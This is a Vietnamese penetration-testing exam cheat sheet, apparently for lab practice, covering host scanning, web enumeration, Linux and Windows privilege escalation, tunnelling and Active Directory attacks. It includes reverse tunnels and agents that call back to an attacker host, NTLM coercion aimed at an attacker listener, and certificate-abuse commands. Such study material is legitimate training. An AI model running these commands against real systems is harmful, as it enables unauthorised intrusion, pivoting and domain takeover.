# 11. QUICK REFERENCE (1 TRANG)

## Vào phòng

```bash
source /home/kali/OnThi_2026/env.sh
cd /home/kali/OnThi_2026 && ./check_env.sh
mkdir -p notes flags
```

## Per host

```bash
nmap -Pn -n -p- --min-rate 3000 -T4 -oA all_tcp <IP>
ports=$(grep -oP '\d+(?=/open)' all_tcp.nmap | sort -n | paste -sd,)
nmap -Pn -n -p$ports -sCV -O --script default,vuln -oA services <IP>
nmap -Pn -sU --top-ports 100 -sV -oA udp <IP>
```

## Web

```bash
whatweb -a 3 http://<IP>
curl -skI http://<IP>
gobuster dir -u http://<IP> -w /usr/share/dirb/wordlists/common.txt -x php,bak,zip,js,json -t 30
ffuf -u http://<IP>/FUZZ -w /home/kali/OnThi_2026/wordlists/seclists/raft-small-words.txt -fc 404
wpscan --url http://<IP>/blog/ -e ap,p,cb,dbe,bf,u
searchsploit <product> <version>
```

**Quan sát:** `Server`, `X-Powered-By`, cookie, meta generator, path (`/wp-content`, `/_next/`, `/certsrv/`, `/manager/html`, `/script`), lỗi (`Whitelabel`, `Whoops`, `Werkzeug`, `ASP.NET`), form upload/fetch/ping/template, JWT, GraphQL, S3.

## Linux privesc

```bash
id; uname -a; sudo -l; sudo -V | head -3
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null
```

- `sudo -l` + GTFOBins
- SUID/cap
- kernel: CopyFail -> DirtyFrag -> Fragnesia -> DirtyClone -> CVE-2024-1086
- `sudo -V` 1.9.14-1.9.17 -> CVE-2025-32463
- creds/config/history/NFS/docker

## Windows privesc

```cmd
whoami /all
whoami /priv
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
icacls "C:\Program Files"
accesschk.exe -uwcqv "Everyone" *
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

- SeImpersonate -> GodPotato/PrintSpoofer
- service unquoted/weak ACL/binary
- DLL hijack
- AlwaysInstallElevated
- creds (unattend, PS history, cmdkey)
- build -> RoguePlanet/TrustedHive/Dark Elevator/CLFS/afd.sys

## Pivot

```bash
# Ligolo
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert
# agent: ./agent-linux -connect <KALI>:11601 -ignore-cert -retry &
# session -> 1 -> ifconfig -> start
sudo ip route add 10.10.10.0/24 dev ligolo
# listener
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp

# SSH
ssh -D 1080 -N -f user@pivot
ssh -o ProxyCommand="ssh -W %h:%p user@pivot1" -D 1081 -N -f user@pivot2
ssh -L 127.0.0.1:445:DC:445 user@pivot -N -f
ssh -R 0.0.0.0:4444:127.0.0.1:4444 user@pivot -N -f

# Chisel
chisel server -p 8000 --reverse --socks5
chisel client <KALI>:8000 R:socks
chisel server -p 8000 --reverse
chisel client <KALI>:8000 R:4445:DC:445
```

## AD

```bash
nxc smb <DC> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
nxc smb <DC> -u <USER> -p <PASS> -M ntlm_reflection
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
```

- ESC1/ESC8/ESC17 -> certipy
- Server 2025 -> BadSuccessor
- ADCS + patch < 7/2026 -> Certighost
- LDAP signing + patch < 10/2026 -> LDAP Switcheroo
- SMB signing off -> NTLM Reflection
- ACL/RBCD/delegation/DCSync

## Flag

```bash
# Linux
find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' \) 2>/dev/null
# Windows
dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
```

```bash
whoami; id; hostname; ip a; cat flag
```
